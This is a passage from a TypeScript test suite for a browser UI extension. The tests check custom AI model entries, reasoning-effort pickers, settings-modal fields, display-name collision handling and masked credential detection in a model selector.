    const labelSpan = trigger.querySelector<HTMLElement>('span')!;
    await vi.waitFor(() => {
      const effortEl = labelSpan.querySelector<HTMLElement>('.agy-trigger-effort');
      expect(effortEl).toBeTruthy();
      expect(effortEl?.textContent).toBe(' Low');
      expect(effortEl?.classList.contains('opacity-70')).toBe(true);
    });

    // Open picker menu, change Codex 6.2 Astra effort to High -> trigger updates immediately
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center" data-model="models/codex-astra"><span>Codex 6.2 Astra</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')).toBeTruthy());
    await hoverPickerRow(f.dom, menu.querySelector<HTMLElement>('[data-model="models/codex-astra"]')!);
    const highBtn = [...f.document.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.dataset.effort === 'high',
    )!;
    highBtn.click();
    await vi.waitFor(() => {
      expect(labelSpan.querySelector('.agy-trigger-effort')?.textContent).toBe(' High');
    });

    // Switch trigger to a native model with its own effort -> removes custom .agy-trigger-effort immediately
    trigger.setAttribute('data-model-label', 'Gemini 4 Neon Extra High');
    labelSpan.innerHTML = 'Gemini 4 Neon<span class="opacity-70"> Extra High</span>';
    await vi.waitFor(() => {
      expect(labelSpan.querySelector('.agy-trigger-effort')).toBeNull();
    });

    // Switch trigger to another custom reasoning model -> renders its saved effort immediately
    trigger.setAttribute('data-model-label', 'DeepSeek V4.1 Flash');
    labelSpan.textContent = 'DeepSeek V4.1 Flash';
    await vi.waitFor(() => {
      expect(labelSpan.querySelector('.agy-trigger-effort')?.textContent).toBe(' Medium');
    });
  });

  it('keeps Thinking effort unselected options muted even when the first native effort row is selected, and avoids inline color overrides under native CSS vars', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-terra',
      displayName: 'Codex 6.1 Terra',
      externalModelName: 'codex-6.1-terra',
      reasoningEffort: 'low',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [codexModel]);
    await settle();

    // Case A (no native CSS vars): FIRST native effort row (Gemini 4 Neon) IS SELECTED (white #fff)
    // and SECOND native effort row (Gemini 4 Carbon) is unselected (muted grey #bcbdc6)
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.style.fontSize = '14px';
    menu.innerHTML = `
      <div style="font-size:12px">Model</div>
      <div role="menuitem" aria-haspopup="menu" class="flex items-center text-foreground" style="font-size:13px;padding:4px 8px;color:rgb(255, 255, 255)">
        <span class="flex items-center"><span data-testid="model-selector-effort-group" style="font-size:12px">Gemini 4 Neon</span><span style="font-size:12px;opacity:0.7">Extra High</span></span>
        <span class="ml-auto flex shrink-0 pl-1"><svg width="14" height="14" viewBox="0 -960 960 960"><path d="M382-339.38Z"></path></svg></span>
        <span class="flex shrink-0 pl-1 opacity-50"><svg width="14" height="14" viewBox="0 -960 960 960"><path d="M517.85-480Z"></path></svg></span>
      </div>
      <div role="menuitem" aria-haspopup="menu" class="flex items-center text-secondary-foreground" style="font-size:13px;padding:4px 8px;color:rgb(188, 189, 198)">
        <span class="flex items-center"><span data-testid="model-selector-effort-group" style="font-size:12px">Gemini 4 Carbon</span><span style="font-size:12px;opacity:0.7">Medium</span></span>
        <span class="flex shrink-0 pl-1 opacity-50"><svg width="14" height="14" viewBox="0 -960 960 960"><path d="M517.85-480Z"></path></svg></span>
      </div>
      <div role="menuitem" class="flex items-center text-secondary-foreground" data-model="models/codex-terra" style="font-size:13px;padding:4px 8px;color:rgb(188, 189, 198)">
        <span>Codex 6.1 Terra</span>
      </div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')).toBeTruthy());

    const terraRow = menu.querySelector<HTMLElement>('[data-model="models/codex-terra"]')!;
    const panel = (await hoverPickerRow(f.dom, terraRow))!;
    const unselectedOpt = [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.getAttribute('aria-checked') === 'false',
    )!;
    const selectedOpt = [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.getAttribute('aria-checked') === 'true',
    )!;
    // Unselected options MUST NOT inherit rgb(255, 255, 255) from selected Gemini 4 Neon!
    expect(unselectedOpt.style.color).toBe('rgb(188, 189, 198)');
    expect(selectedOpt.style.color).toBe('rgb(255, 255, 255)');

    // Case B: When native Antigravity CSS vars exist on :root, do NOT stamp inline color/fontWeight onto options
    f.document.documentElement.style.setProperty('--secondary-foreground', '#BCBDC6');
    f.document.documentElement.style.setProperty('--foreground', '#FFFFFF');
    menu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => expect(menu.querySelector('.agy-model-search-input')).toBeNull());
    menu.setAttribute('data-state', 'open');
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')).toBeTruthy());

    // Also test dynamic selected accessory binding when native check span is added after mount
    const dynamicCheck = f.document.createElement('span');
    dynamicCheck.className = 'ml-auto shrink-0';
    dynamicCheck.innerHTML =
      '<svg data-testid="menu-item-check" width="14" height="14" viewBox="0 -960 960 960"><path d="M382-339.38Z"></path></svg>';
    terraRow.append(dynamicCheck);
    await vi.waitFor(() => expect(dynamicCheck.hasAttribute('data-agy-effort-accessory')).toBe(true));
    dynamicCheck.click();
    const nativeVarsPanel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
    expect(nativeVarsPanel).toBeTruthy();
    const nativeUnsel = [...nativeVarsPanel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.getAttribute('aria-checked') === 'false',
    )!;
    const nativeSel = [...nativeVarsPanel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.getAttribute('aria-checked') === 'true',
    )!;
    expect(nativeUnsel.style.color).toBe('');
    expect(nativeUnsel.style.fontWeight).toBe('');
    expect(nativeSel.style.color).toBe('');
    expect(nativeSel.style.fontWeight).toBe('');
    // Cloned SVGs must strip native `data-testid`/`id` and never freeze inline color on info icon or effort value under native theme.
    const clonedCheck = nativeSel.querySelector<SVGSVGElement>('.agy-reasoning-check svg')!;
    expect(clonedCheck).toBeTruthy();
    expect(clonedCheck.hasAttribute('data-testid')).toBe(false);
    expect(clonedCheck.hasAttribute('id')).toBe(false);
    const clonedInfo = nativeVarsPanel.querySelector<SVGSVGElement>('.agy-reasoning-info svg')!;
    expect(clonedInfo).toBeTruthy();
    expect(clonedInfo.style.color).toBe('');
    const effortValue = terraRow.querySelector<HTMLElement>('.agy-reasoning-value')!;
    expect(effortValue.style.color).toBe('');
    expect(effortValue.style.fontWeight).toBe('');

    // Overlay inputs/items and Settings inputs must carry native Antigravity `no-focus-ring`
    // so `body[data-agy-theme] :is(...):focus-visible:not(.no-focus-ring)` never stamps an outer blue ring.
    expect(menu.querySelector('.agy-model-search-input')?.classList.contains('no-focus-ring')).toBe(true);
    expect(terraRow.querySelector('.agy-reasoning-trigger')?.classList.contains('no-focus-ring')).toBe(true);
    expect(nativeUnsel.classList.contains('no-focus-ring')).toBe(true);
    expect(f.document.getElementById('agy-model-search')?.classList.contains('no-focus-ring')).toBe(true);
    const styleText = f.document.getElementById('agy-manager-style')?.textContent || '';
    expect(styleText).toContain('.agy-model-search-input:focus-visible');
    expect(styleText).toContain('#agy-custom-models-section :focus-visible:not(.no-focus-ring)');
  });

  it('shows inline error and re-enables options when saving reasoning effort fails, and applies no-focus-ring to diagnostics export textarea', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-err',
      displayName: 'Codex Err',
      externalModelName: 'codex-err',
      reasoningEffort: 'low',
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [codexModel]);
    f.handlers['storage:set-model-reasoning-effort'] = () => ({ success: false, error: 'Disk locked' });
    f.handlers['storage:get-diagnostics'] = () => ({
      success: true,
      active: 0,
      summary: {},
      recentModels: [],
      requests: [],
    });
    await settle();

    // Diagnostics textarea carries `no-focus-ring`
    const diagBtn = [...f.document.querySelectorAll<HTMLButtonElement>('#agy-custom-models-section button')].find(
      (btn) => btn.textContent === 'Diagnostics',
    )!;
    diagBtn.click();
    await vi.waitFor(() => expect(f.document.getElementById('agy-diagnostics-export')).toBeTruthy());
    expect(f.document.getElementById('agy-diagnostics-export')?.classList.contains('no-focus-ring')).toBe(true);
    f.document.getElementById('agy-modal-overlay')?.remove();

    // Failing reasoning effort save displays error text and re-enables controls
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" data-model="models/codex-err"><span>Codex Err</span></div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')).toBeTruthy());
    const row = menu.querySelector<HTMLElement>('[data-model="models/codex-err"]')!;
    await hoverPickerRow(f.dom, row);
    const highBtn = [...f.document.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.dataset.effort === 'high',
    )!;
    highBtn.click();
    await vi.waitFor(() => {
      expect(f.document.querySelector('.agy-reasoning-error')?.textContent).toContain('Disk locked');
    });
    expect(highBtn.disabled).toBe(false);
    expect(f.document.querySelector('.agy-reasoning-panel')?.hasAttribute('aria-busy')).toBe(false);
  });

  it('supports reasoning effort across OpenAI-compatible, Anthropic, and Google providers with valid default effort options', async () => {
    const models = [
      {
        ...model,
        name: 'models/claude-sonnet',
        displayName: 'Claude Sonnet',
        provider: 'anthropic',
        apiFormat: 'anthropic',
        externalModelName: 'claude-sonnet-4-6',
        reasoningEffort: 'max',
      },
      {
        ...model,
        name: 'models/gemini-pro',
        displayName: 'Gemini Custom',
        provider: 'google',
        apiFormat: 'google',
        externalModelName: 'gemini-2.5-pro',
        reasoningEffort: 'high',
      },
      {
        ...model,
        name: 'models/openrouter-r1',
        displayName: 'OpenRouter R1',
        provider: 'openrouter',
        apiFormat: 'openai',
        apiUrl: 'https://openrouter.ai/api/v1/chat/completions',
        externalModelName: 'deepseek/deepseek-r1',
        reasoningEffort: 'high',
      },
      {
        ...model,
        name: 'models/ollama-qwen',
        displayName: 'Ollama Qwen',
        provider: 'ollama',
        apiFormat: 'openai',
        apiUrl: 'http://127.0.0.1:11434/v1',
        externalModelName: 'qwen3:8b',
        reasoningEffort: 'medium',
      },
      {
        ...model,
        name: 'models/openai-gpt',
        displayName: 'OpenAI GPT',
        provider: 'openai',
        apiFormat: 'openai',
        externalModelName: 'o3',
        reasoningEffort: 'low',
      },
      {
        ...model,
        name: 'models/no-think',
        displayName: 'No Think',
        provider: 'anthropic',
        apiFormat: 'anthropic',
        externalModelName: 'claude-haiku',
        supportsThinking: false,
      },
    ];
    const f = await fixture(
      `<button type="button" data-testid="model-selector-trigger" data-model-label="Claude Sonnet">
         <span>Claude Sonnet</span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      models,
    );
    await settle();

    // Trigger shows effort for Anthropic model
    const trigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    expect(trigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' Max');

    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" data-model="models/claude-sonnet"><span>Claude Sonnet</span></div>
      <div role="menuitem" data-model="models/gemini-pro"><span>Gemini Custom</span></div>
      <div role="menuitem" data-model="models/openrouter-r1"><span>OpenRouter R1</span></div>
      <div role="menuitem" data-model="models/ollama-qwen"><span>Ollama Qwen</span></div>
      <div role="menuitem" data-model="models/openai-gpt"><span>OpenAI GPT</span></div>
      <div role="menuitem" data-model="models/no-think"><span>No Think</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);

    await vi.waitFor(() => {
      expect(menu.querySelector('[data-model="models/claude-sonnet"] .agy-reasoning-value')?.textContent).toBe('Max');
      expect(menu.querySelector('[data-model="models/gemini-pro"] .agy-reasoning-value')?.textContent).toBe('High');
      expect(menu.querySelector('[data-model="models/openrouter-r1"] .agy-reasoning-value')?.textContent).toBe('High');
      expect(menu.querySelector('[data-model="models/ollama-qwen"] .agy-reasoning-value')?.textContent).toBe('Medium');
    });
    expect(menu.querySelector('[data-model="models/no-think"] .agy-reasoning-control')).toBeNull();

    // OpenAI Chat Completions must NOT show 'max' or 'ultra' by default
    let panel = (await hoverPickerRow(f.dom, menu.querySelector<HTMLElement>('[data-model="models/openai-gpt"]')!))!;
    let values = [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].map((b) => b.dataset.effort);
    expect(values).not.toContain('max');
    expect(values).not.toContain('ultra');

    // Anthropic and OpenRouter allow 'max' (but not 'ultra') when unset
    panel = (await hoverPickerRow(f.dom, menu.querySelector<HTMLElement>('[data-model="models/claude-sonnet"]')!))!;
    values = [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].map((b) => b.dataset.effort);
    expect(values).toContain('max');
    expect(values).not.toContain('ultra');

    panel = (await hoverPickerRow(f.dom, menu.querySelector<HTMLElement>('[data-model="models/openrouter-r1"]')!))!;
    values = [...panel.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].map((b) => b.dataset.effort);
    expect(values).toContain('max');
    expect(values).not.toContain('ultra');
  });

  it('edits supportsThinking, supportedReasoningEfforts, and defaultReasoningEffort in the Settings modal', async () => {
    const f = await fixture(undefined, [model]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);

    // Standard OpenAI modal defaults exclude max/ultra
    const effortSelect = f.document.getElementById('agy-reasoning-effort') as HTMLSelectElement;
    const defaultSelect = f.document.getElementById('agy-default-reasoning-effort') as HTMLSelectElement;
    expect(effortSelect).toBeTruthy();
    expect(defaultSelect).toBeTruthy();
    expect([...effortSelect.options].map((o) => o.value)).not.toContain('max');
    expect([...effortSelect.options].map((o) => o.value)).not.toContain('ultra');

    const thinkingSelect = f.input('agy-supports-thinking', 'true') as unknown as HTMLSelectElement;
    expect(thinkingSelect.value).toBe('true');

    for (const val of ['low', 'medium', 'high']) {
      const box = f.document.querySelector<HTMLInputElement>(`#agy-supported-reasoning-efforts input[value="${val}"]`)!;
      expect(box).toBeTruthy();
      box.checked = true;
      box.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    }
    expect([...effortSelect.options].map((o) => o.value)).toEqual(['', 'low', 'medium', 'high']);
    expect([...defaultSelect.options].map((o) => o.value)).toEqual(['', 'low', 'medium', 'high']);

    defaultSelect.value = 'medium';
    defaultSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    effortSelect.value = 'high';
    await f.click('Save model');

    expect(f.getModels()[0]).toMatchObject({
      supportsThinking: true,
      supportedReasoningEfforts: ['low', 'medium', 'high'],
      defaultReasoningEffort: 'medium',
      reasoningEffort: 'high',
    });

    // Re-open Edit and verify persisted controls
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-supports-thinking').value).toBe('true');
    expect(f.input('agy-default-reasoning-effort').value).toBe('medium');
    expect(
      [...f.document.querySelectorAll<HTMLInputElement>('#agy-supported-reasoning-efforts input:checked')].map(
        (i) => i.value,
      ),
    ).toEqual(['low', 'medium', 'high']);
  });

  it('preserves legacy anthropic apiFormat for deepseek/kimi/fireworks/lmstudio/llamacpp when apiFormat is omitted', async () => {
    for (const provider of ['deepseek', 'kimi', 'fireworks', 'lmstudio', 'llamacpp']) {
      const legacyModel = {
        name: `models/legacy-${provider}`,
        displayName: `Legacy ${provider}`,
        provider,
        apiUrl: 'https://legacy.example/v1/messages',
        apiKey: '********',
        externalModelName: `${provider}-chat`,
        enabled: true,
      };
      const f = await fixture(undefined, [legacyModel]);
      await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
      expect(f.input('agy-api-format').value).toBe('anthropic');
      await f.click('Save model');
      expect(f.getModels()[0].apiFormat).toBe('anthropic');
    }
  });

  it('prevents Edit -> Fetch -> Add Selected from leaking model A hidden fields onto model B, and preserves hidden fields on Duplicate', async () => {
    const modelA = {
      ...model,
      name: 'models/model-a',
      displayName: 'Model A',
      externalModelName: 'model-a',
      supportsThinking: false,
      supportsVision: false,
      idleTimeout: 12000,
      retryBudgetMs: 90000,
      gateway: true,
      contextWindow: 32000,
      description: 'Secret Model A description',
      supportedReasoningEfforts: ['low'],
      defaultReasoningEffort: 'low',
    };
    const f = await fixture(undefined, [modelA]);
    f.handlers['storage:discover-models'] = () => ({
      success: true,
      models: [
        {
          id: 'model-b',
          displayName: 'Model B',
          contextWindow: 128000,
          maxOutputTokens: 16384,
          supportsVision: true,
          supportsThinking: true,
        },
      ],
    });

    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    await f.click('Fetch provider models');
    await f.click('Select all');
    await f.click('Add selected');

    const modelB = f.getModels().find((entry) => entry.externalModelName === 'model-b')!;
    expect(modelB).toBeTruthy();
    expect(modelB.supportsThinking).toBe(true);
    expect(modelB.supportsVision).toBe(true);
    expect(modelB.contextWindow).toBe(128000);
    expect(modelB.gateway).toBeUndefined();
    expect(modelB.idleTimeout).toBeUndefined();
    expect(modelB.retryBudgetMs).toBeUndefined();
    expect(modelB.supportedReasoningEfforts).toBeUndefined();
    expect(modelB.defaultReasoningEffort).toBeUndefined();
    expect(modelB.description || '').toBe('');
    await f.click('Close');

    // Duplicate MUST preserve supportsThinking, idleTimeout, retryBudgetMs, gateway
    const rowA = f.document.querySelector<HTMLElement>('[data-model-name="models/model-a"]')!;
    await f.click('Duplicate', rowA);
    await f.click('Save model');
    const dupA = f.getModels().find((entry) => entry.name === 'models/model-a-copy')!;
    expect(dupA).toMatchObject({
      copyFrom: 'models/model-a',
      supportsThinking: false,
      idleTimeout: 12000,
      retryBudgetMs: 90000,
      gateway: true,
    });
    expect(dupA).not.toHaveProperty('originalName');
  });

  it('aligns Google account masked secret detection with ModelStore without false positives on tokens containing ***', async () => {
    const f = await fixture(undefined, [
      {
        ...model,
        provider: 'google-cloudcode',
        apiFormat: 'google',
        apiKey: '',
        googleAccounts: [
          {
            id: 'acc-1',
            clientId: 'desktop.apps.googleusercontent.com',
            refreshToken: '********',
            accessToken: '********',
            authMode: 'antigravity',
          },
        ],
      },
    ]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    await f.click('Edit account');
    f.input('agy-account-id', 'acc-renamed');
    await f.click('Apply account');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('Keep the account ID unchanged');

    // Real credential containing *** or ... must be allowed when changing account ID
    f.input('agy-account-refresh-token', '1//0g_real***token...value');
    f.input('agy-account-access-token', 'ya29.real***access');
    await f.click('Apply account');
    expect(f.document.getElementById('agy-google-accounts-list')!.textContent).toContain('acc-renamed');
  });

  it('handles duplicate displayName collision between native and custom models in picker and composer trigger', async () => {
    const customOpus = {
      ...model,
      name: 'models/my-opus',
      displayName: 'Claude Opus 4.5',
      provider: 'anthropic',
      apiFormat: 'anthropic',
      externalModelName: 'claude-opus-4-5',
      reasoningEffort: 'high',
    };
    const f = await fixture(
      `<button type="button" data-testid="model-selector-trigger" data-model-label="Claude Opus 4.5">
         <span>Claude Opus 4.5</span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      [customOpus],
    );
    await settle();

    // Open menu containing BOTH native row and proxy-disambiguated custom row so DOM observer learns the collision
    const trigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center"><span>Claude Opus 4.5</span></div>
      <div role="menuitem" class="flex items-center"><span>Claude Opus 4.5 (my-opus)</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);

    await vi.waitFor(() => {
      const rows = [...menu.querySelectorAll<HTMLElement>('[role="menuitem"]')];
      const nativeRow = rows.find((r) => r.textContent?.trim() === 'Claude Opus 4.5')!;
      const customRow = rows.find((r) => r.textContent?.includes('Claude Opus 4.5 (my-opus)'))!;
      expect(nativeRow.querySelector('.agy-reasoning-control')).toBeNull();
      expect(customRow.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
      // Native trigger MUST NOT display .agy-trigger-effort once collision is detected in the picker
      expect(trigger.querySelector('.agy-trigger-effort')).toBeNull();
    });

    // Disambiguated custom trigger DOES display .agy-trigger-effort
    trigger.setAttribute('data-model-label', 'Claude Opus 4.5 (my-opus)');
    trigger.querySelector('span')!.textContent = 'Claude Opus 4.5 (my-opus)';
    await vi.waitFor(() => {
      expect(trigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' High');
    });
  });

  it('handles numbered #N disambiguation collisions when native already uses base and base (shortName)', async () => {
    const customOpus = {
      ...model,
      name: 'models/my-opus',
      displayName: 'Claude Opus 4.5',
      provider: 'anthropic',
      apiFormat: 'anthropic',
      externalModelName: 'claude-opus-4-5',
      reasoningEffort: 'high',
    };
    const f = await fixture(
      `<button type="button" data-testid="model-selector-trigger" data-model-label="Claude Opus 4.5 (my-opus)">
         <span>Claude Opus 4.5 (my-opus)</span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      [customOpus],
    );
    await settle();

    const trigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center"><span>Claude Opus 4.5</span></div>
      <div role="menuitem" class="flex items-center"><span>Claude Opus 4.5 (my-opus)</span></div>
      <div role="menuitem" class="flex items-center"><span>Claude Opus 4.5 (my-opus #2)</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);

    await vi.waitFor(() => {
      const rows = [...menu.querySelectorAll<HTMLElement>('[role="menuitem"]')];
      const nativeBaseRow = rows.find((r) => r.querySelector('span')?.textContent?.trim() === 'Claude Opus 4.5')!;
      const nativeDisambigRow = rows.find(
        (r) => r.querySelector('span')?.textContent?.trim() === 'Claude Opus 4.5 (my-opus)',
      )!;
      const customNumberedRow = rows.find(
        (r) => r.querySelector('span')?.textContent?.trim() === 'Claude Opus 4.5 (my-opus #2)',
      )!;
      expect(nativeBaseRow.querySelector('.agy-reasoning-control')).toBeNull();
      expect(nativeDisambigRow.querySelector('.agy-reasoning-control')).toBeNull();
      expect(customNumberedRow.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
      // Native base (my-opus) trigger MUST NOT display .agy-trigger-effort once #2 is detected
      expect(trigger.querySelector('.agy-trigger-effort')).toBeNull();
    });

    // Numbered custom trigger DOES display .agy-trigger-effort
    trigger.setAttribute('data-model-label', 'Claude Opus 4.5 (my-opus #2)');
    trigger.querySelector('span')!.textContent = 'Claude Opus 4.5 (my-opus #2)';
    await vi.waitFor(() => {
      expect(trigger.querySelector('.agy-trigger-effort')?.textContent).toBe(' High');
    });

    // Switching back to native base or native base (shortName) removes .agy-trigger-effort
    trigger.setAttribute('data-model-label', 'Claude Opus 4.5 (my-opus)');
    trigger.querySelector('span')!.textContent = 'Claude Opus 4.5 (my-opus)';
    await vi.waitFor(() => {
      expect(trigger.querySelector('.agy-trigger-effort')).toBeNull();
    });
  });

  it('fails closed on ambiguous #N gaps without native IDs and attaches strictly to confirmed catalogDisplayName when provided', async () => {
    const customGap = {
      ...model,
      name: 'models/custom',
      displayName: 'Model',
      provider: 'anthropic',
      apiFormat: 'anthropic',
      externalModelName: 'claude-opus-4-5',
      reasoningEffort: 'high',
    };
    const f = await fixture(
      `<button type="button" data-testid="model-selector-trigger" data-model-label="Model (custom #3)">
         <span>Model (custom #3)</span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      [customGap],
    );
    await settle();

    // Case 1: Unlabeled menu with native #3 + catalog-assigned #2 gap -> must NOT misattach controls to native #3.
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center"><span>Model</span></div>
      <div role="menuitem" class="flex items-center"><span>Model (custom)</span></div>
      <div role="menuitem" class="flex items-center"><span>Model (custom #2)</span></div>
      <div role="menuitem" class="flex items-center"><span>Model (custom #3)</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);
    await settle();

    const rows = [...menu.querySelectorAll<HTMLElement>('[role="menuitem"]')];
    const row2 = rows.find((r) => r.querySelector('span')?.textContent?.trim() === 'Model (custom #2)')!;
    const row3 = rows.find((r) => r.querySelector('span')?.textContent?.trim() === 'Model (custom #3)')!;
    expect(row3.querySelector('.agy-reasoning-control')).toBeNull();
    expect(row2.querySelector('.agy-reasoning-control')).toBeNull();
    const trigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    expect(trigger.querySelector('.agy-trigger-effort')).toBeNull();

    // Case 2: When confirmed catalogDisplayName is known ('Model (custom #2)'), controls attach strictly to #2.
    const f2 = await fixture(
      `<button type="button" data-testid="model-selector-trigger" data-model-label="Model (custom #3)">
         <span>Model (custom #3)</span>
       </button>
       <section id="settings"><h2>Models &amp; Usage</h2></section>`,
      [{ ...customGap, catalogDisplayName: 'Model (custom #2)' } as typeof customGap],
    );
    await settle();
    const menu2 = f2.document.createElement('div');
    menu2.setAttribute('role', 'menu');
    menu2.setAttribute('data-state', 'open');
    menu2.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center"><span>Model</span></div>
      <div role="menuitem" class="flex items-center"><span>Model (custom)</span></div>
      <div role="menuitem" class="flex items-center"><span>Model (custom #2)</span></div>
      <div role="menuitem" class="flex items-center"><span>Model (custom #3)</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f2.document.body.append(menu2);
    const trigger2 = f2.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    await vi.waitFor(() => {
      const rows2 = [...menu2.querySelectorAll<HTMLElement>('[role="menuitem"]')];
      const confirmedRow2 = rows2.find((r) => r.querySelector('span')?.textContent?.trim() === 'Model (custom #2)')!;
      const nativeRow3 = rows2.find((r) => r.querySelector('span')?.textContent?.trim() === 'Model (custom #3)')!;
      expect(confirmedRow2.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
      expect(nativeRow3.querySelector('.agy-reasoning-control')).toBeNull();
      expect(trigger2.querySelector('.agy-trigger-effort')).toBeNull();
    });
    trigger2.setAttribute('data-model-label', 'Model (custom #2)');
    trigger2.querySelector('span')!.textContent = 'Model (custom #2)';
    await vi.waitFor(() => {
      expect(trigger2.querySelector('.agy-trigger-effort')?.textContent).toBe(' High');
    });
  });

  it('does not overwrite full customModelsCache with stripped pickerModels on cold save and refreshes on stale-target error', async () => {
    const richModel = {
      ...model,
      name: 'models/cold-rich',
      displayName: 'Cold Rich',
      externalModelName: 'cold-rich',
      contextWindow: 128000,
      maxOutputTokens: 16384,
      supportsVision: true,
      supportsThinking: true,
      reasoningEffort: 'low',
    };
    const pendingLoads: Array<() => void> = [];
    const f = await fixture(
      '<div>No settings here</div>',
      [richModel],
      'http://127.0.0.1:54321/c/conv',
      ({ dom, setHandler, getModels }) => {
        // Seed ONLY sessionStorage picker cache BEFORE DOMContentLoaded and defer IPC so customModelsCache stays genuinely cold
        dom.window.sessionStorage.setItem(
          'agy_custom_models_picker_cache_v1',
          JSON.stringify([
            {
              name: richModel.name,
              displayName: richModel.displayName,
              provider: richModel.provider,
              apiUrl: richModel.apiUrl,
              externalModelName: richModel.externalModelName,
              apiFormat: richModel.apiFormat,
              enabled: true,
              supportsThinking: true,
              reasoningEffort: 'low',
            },
          ]),
        );
        setHandler(
          'storage:get-custom-models',
          () =>
            new Promise((resolve) => {
              pendingLoads.push(() => resolve(structuredClone(getModels())));
            }),
        );
      },
    );
    // Initial warm-up IPC is still in flight -> customModelsCache is genuinely cold
    expect(pendingLoads.length).toBeGreaterThanOrEqual(1);

    const mountMenu = () => {
      const m = f.document.createElement('div');
      m.setAttribute('role', 'menu');
      m.setAttribute('data-state', 'open');
      m.innerHTML = `
        <div>Model</div>
        <div role="menuitem" data-model="models/cold-rich"><span>Cold Rich</span></div>
        <div role="menuitem">View Usage</div>
      `;
      f.document.body.append(m);
      return m;
    };

    const menu = mountMenu();
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')?.textContent).toBe('Low'));

    const row = menu.querySelector<HTMLElement>('[data-model="models/cold-rich"]')!;
    await hoverPickerRow(f.dom, row);
    const highBtn = [...f.document.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.dataset.effort === 'high',
    )!;
    highBtn.click();
    await vi.waitFor(() => expect(row.querySelector('.agy-reasoning-value')?.textContent).toBe('High'));

    // Cold save must update sessionStorage and backend without monkey-patching window.fetch or losing rich fields
    expect(f.dom.window.fetch).toBe(f.nativeFetch);
    const updatedPickerCache = JSON.parse(
      f.dom.window.sessionStorage.getItem('agy_custom_models_picker_cache_v1') || '[]',
    ) as Array<{ name: string; reasoningEffort?: string }>;
    expect(updatedPickerCache.find((entry) => entry.name === richModel.name)?.reasoningEffort).toBe('high');
    expect(f.getModels()[0]).toMatchObject({
      contextWindow: 128000,
